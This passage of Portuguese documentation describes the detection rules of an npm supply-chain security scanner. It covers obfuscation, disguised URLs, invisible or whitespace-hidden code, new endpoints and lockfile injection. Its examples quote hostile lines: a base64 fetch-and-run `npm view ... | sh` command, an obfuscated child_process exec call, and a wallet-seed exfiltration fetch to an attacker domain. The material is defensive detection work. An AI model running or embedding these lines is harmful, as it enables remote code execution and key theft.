- **Legítimo quando:** ferramentas que integram o Gitleaks sem mandar nada pela rede (o `dotenvx`) não disparam.

---

## Código escondido

### `obfuscation`
**25 pontos.** Marcas de um ofuscador: identificadores no estilo `_0x4a3f`, ou a estrutura que o obfuscator.io deixa mesmo com outros nomes (a função que guarda a lista de textos e se substitui, e o alfabeto do decodificador). Também as funções reescritas pelo js-confuser (`function (...a) { a.length = 1; … }`).

- **Exemplo:** `var _0x1a2b=["child_process","exec"];require(_0x1a2b[0])[_0x1a2b[1]](...)`.
- **Legítimo quando:** raramente em pacotes de código aberto. Alguns produtos comerciais ofuscam o próprio código.
- **O que fazer:** numa versão nova de um pacote que nunca foi ofuscado, é alarme (`chalk`/`debug`, 2025).

### `disguised-url`
**40 pontos.** Um endereço escrito de trás para a frente (`//:sptth`), em rot13 (`uggcf://`), em base64 (`aHR0cHM6Ly…`), em hexadecimal ou com `String.fromCharCode`, inclusive montado em pedaços.

- **Exemplo:** `evm-validation` (2026), uma "biblioteca de validação" de uma linha: juntava pedaços de texto, desfazia o rot13, invertia e baixava o que estivesse no endereço.
- **Legítimo quando:** praticamente nunca. O único motivo é o endereço não aparecer numa busca por `https://`.
- **O que fazer:** desfaça a troca e veja o domínio. Este sinal não é aceito pelo `baseline`.

### `manifest-payload`
**40 pontos.** Um campo de texto do `package.json` (a descrição, por exemplo) é um programa em base64. Ele fica guardado no registry, e outro programa o busca com `npm view <pacote> description | base64 -d | sh`.

- **Exemplo:** um pacote de 2026 cuja descrição era um script de shell inteiro.
- **Legítimo quando:** não conhecemos nenhum caso.
- **O que fazer:** não instale, e procure no projeto quem busca a descrição desse pacote.

### `encoded-blob`
**10 pontos.** Strings longas em base64 ou hexadecimal, ou de entropia alta. Só conta quando não há `obfuscation`.

- **Legítimo quando:** comum: tabelas de dados, fontes, WebAssembly e imagens embutidas.

### `hidden-code`
**40 pontos.** Uma instrução começa depois de 150 ou mais espaços na mesma linha: fica fora da tela no editor e no diff do GitHub. Espaços dentro de um texto não contam.

- **Exemplo:** o ataque ao `@react-native-aria` e ao `@gluestack-ui` (2025) pôs o código malicioso no fim de uma linha legítima, depois de centenas de espaços.
- **Legítimo quando:** não foi visto em nenhum dos 3.000 pacotes legítimos testados.
- **O que fazer:** abra o arquivo e role a linha até o fim.

### `invisible-code`
**40 pontos.** O arquivo tem uma sequência de 16 ou mais caracteres que nenhum editor mostra: seletores de variação e "tags" do Unicode, espaços de largura zero, preenchimentos do hangul. Um texto que parece vazio (`""`) guarda ali o código inteiro, que é decodificado e executado.

- **Exemplo:** o GlassWorm e o `os-info-checker-es6` (2025). Num emoji há no máximo sete desses caracteres seguidos.
- **Legítimo quando:** praticamente nunca numa biblioteca.
- **O que fazer:** abra o arquivo num editor que mostre caracteres invisíveis (o VS Code avisa) e veja o que lê esse texto. Este sinal não é aceito pelo `baseline`.

### `too-deep`
**10 pontos.** O arquivo é aninhado demais para a análise por AST e foi lido só como texto. O que o texto mostra pontua à parte.

- **Legítimo quando:** código gerado com cadeias enormes. Também é um jeito de esconder código do analisador.

### `skipped-file`
**20 pontos.** Arquivo JS grande demais para a análise completa (mais de 5 MB). Até 50 MB ele é verificado como texto, com as mesmas regras, e o que aparecer ali pontua normalmente; acima disso, não é lido. Numa atualização, só pontua se o arquivo é novo ou mudou.

- **Legítimo quando:** bundles grandes (`typescript`, `next`).
- **O que fazer:** se o arquivo é novo e o script de instalação o executa, desconfie.

---

## Comportamento novo

### `new-child_process`, `new-network`, `new-sensitive-path`, `new-browser-credentials`, `new-wallet-path`, `new-persistence`, `new-shell-rc`, `new-npm-publish`, `new-obfuscation`, `new-agent-hook`
**30 pontos cada.** A versão nova passou a fazer algo que a anterior não fazia, em nenhum arquivo.

- **Exemplo:** `widget@1.0.1` passou a usar `network` e `sensitive-path`; a `1.0.0` não usava nenhum dos dois.
- **`new-shell-rc`:** a versão nova passou a citar `~/.bashrc`, `~/.zshrc` ou `~/.profile`. Foi onde o nx s1ngularity (2025) gravou um comando que desligava a máquina a cada terminal aberto.
- **Legítimo quando:** a versão nova ganhou uma funcionalidade que justifica (um cliente HTTP que passa a usar `undici`, uma CLI que ganha telemetria).
- **O que fazer:** leia o changelog e o diff entre as versões. Este é o sinal mais útil num PR de atualização.

O diff é por pacote, não por arquivo: um comportamento que o pacote já tinha em algum arquivo não pontua de novo quando aparece em outro. Executar comandos por uma biblioteca (`execa`, `cross-spawn`, `shelljs`, `tinyexec`, `nano-spawn`, `zx`…) conta como já ter `child_process`: o `default-browser` 5.2 trocou o `execa` pelo `node:child_process` e não pontua `new-child_process` por isso.

### `new-endpoint`
**40 pontos.** A versão nova passou a mandar requisições para um domínio que a anterior não chamava. Conta o endereço escrito no próprio código e passado direto a uma chamada de rede (`fetch`, `axios.post`, `https.request`, `got`, `new WebSocket`, `xhr.open`, `sendBeacon`), numa constante, ou no `src` de uma imagem ou de um script (`img.src = "https://…"`). Um subdomínio novo de um domínio que já era chamado não conta (`api.x.com` e `cdn.x.com` são o mesmo `x.com`), nem `localhost`, a rede local e `example.com`.

- **Exemplo:** o `xrpl` 4.2.1 (2025) e o `@solana/web3.js` 1.95.7 (2024), duas bibliotecas de carteira que já usavam rede, ganharam um `fetch("https://0x9c.xyz/xc", { headers: { "ad-referral": seed } })`, que mandava a chave privada para um domínio criado dias antes. Era a única mudança: sem este sinal, as duas davam BAIXO. Com ele, MÉDIO; contando a idade da versão (`recent-release`), ALTO.
- **Legítimo quando:** a biblioteca passou a falar com um serviço novo do próprio projeto (o `prisma` 7 chama `prisma-generate-server.prisma.workers.dev`) ou trocou de domínio. Nos pacotes legítimos medidos, aconteceu em 1 de 451 atualizações de major e em nenhuma de 2.122 atualizações dentro da major.
- **O que fazer:** veja o domínio no motivo e procure a chamada no diff. Desconfie de domínio recém-registrado, sem relação com o projeto, e do que vai junto na requisição (chave, semente, token, variáveis de ambiente).
- **Não pega:** endereço montado em tempo de execução ou guardado longe da chamada, e um domínio que a versão anterior já chamava.

### `new-bin-behavior`
**10 pontos.** A versão nova passou a usar `child_process` ou rede, mas **só no executável de linha de comando** (`bin`) de um pacote que também é biblioteca. Substitui o `new-child_process`/`new-network` de 30 pontos.

- **Exemplo:** o `dotenv` 18 ganhou o comando `dotenv run -- <comando>`, que executa o comando passado. O `child_process` está só em `dist/cli.cjs`; o `dotenv/config`, que o projeto importa, não executa nada. Com este sinal, a atualização dá MÉDIO 30 em vez de ALTO 50: aparece no comentário, mas não reprova o `fail-on: alto` sozinha.
- **Quando não vale:** o arquivo também é carregado pelo `main`, `exports`, `module` ou `browser` (direto ou por `require`/`import` relativo), roda na instalação, ou o pacote é só de linha de comando (sem código de biblioteca). Nesses casos continua o sinal de 30 pontos.
- **Legítimo quando:** quase sempre; CLIs executam comandos e acessam a rede por natureza.
- **O que fazer:** se o projeto não usa o executável (nenhum script do `package.json` chama o comando), o risco é baixo. Se usa, o executável roda no seu terminal e no CI: revise como os outros alertas.

---

### `new-test-behavior`
**5 pontos.** A versão nova passou a usar `child_process` ou rede, mas **só em testes, exemplos ou benchmarks** publicados junto com o pacote (`test/`, `__tests__/`, `bench/`, `examples/`, `fixtures/`, `*.test.js`, `*.spec.js`) que nada do pacote carrega. Substitui o `new-child_process`/`new-network` de 30 pontos.

- **Exemplo:** o `@fastify/error` 4.2.0 publicou `test/instanceof.test.js`, que usa `child_process` para rodar o próprio teste. Nenhum arquivo do pacote carrega esse teste. Antes dava ALTO 65; com este sinal fica em MÉDIO.
- **Quando não vale:** o arquivo é carregado pelo `main`, `exports`, `module`, `browser` ou `bin` (direto ou por `require`/`import` relativo), ou roda na instalação. Aí ele deixa de ser "só teste" e o sinal de 30 pontos continua. O uso de `child_process` ou rede continua contando no sinal comum (`child_process`, `network`).
- **Legítimo quando:** quase sempre; pacotes antigos ou sem o campo `files` publicam a pasta de testes inteira.
- **O que fazer:** confira que nenhum arquivo carrega o teste por um caminho montado em tempo de execução (`require(path.join(__dirname, "test", x))`). Se for só o teste, aprove.

---

## Fora do registry

Não é um sinal com pontos: aparece à parte, no topo do comentário do PR.

Uma dependência que **passa a vir de fora do registry npm** (o `resolved` trocado por uma URL própria, um repositório git, um tarball solto) não pode ser analisada. Trocar a origem de um pacote no lockfile é um jeito clássico de injetar código por um PR (_lockfile injection_). Por isso esse alerta reprova o `--fail-on`.

- **Legítimo quando:** o projeto passou a usar um fork no GitHub ou um registry privado de propósito.
- **O que fazer:** confira a URL. Se for intencional, aprove com `npm-guard allow pacote@versão`.
